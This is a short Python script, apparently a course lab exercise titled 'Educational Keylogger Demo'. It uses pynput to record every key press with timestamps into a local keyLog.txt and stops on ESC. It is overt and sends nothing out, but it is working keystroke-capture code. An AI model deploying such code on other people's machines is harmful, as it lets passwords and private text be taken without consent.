import os
import logging
from pynput.keyboard import Key, Listener

# Save keyLog.txt inside the same folder as this script
log_dir = os.path.dirname(os.path.abspath(__file__))
log_file = os.path.join(log_dir, "keyLog.txt")

logging.basicConfig(
    filename=log_file,
    level=logging.DEBUG,
    format="%(asctime)s: %(message)s",
)


def my_key_on_press(key):
    logging.info(str(key))
    # Press ESC key to stop the keylogger safely
    if key == Key.esc:
        print("\n[!] ESC pressed. Stopping keylogger...")
        return False


if __name__ == "__main__":
    print("=== Educational Keylogger Demo (Exp 5) ===")
    print(f"Logging keystrokes to: {log_file}")
    print("Type anything to test, then press [ESC] to stop.\n")

    with Listener(on_press=my_key_on_press) as listener:
        listener.join()

    print("Done! Open keyLog.txt to view captured keystrokes.")
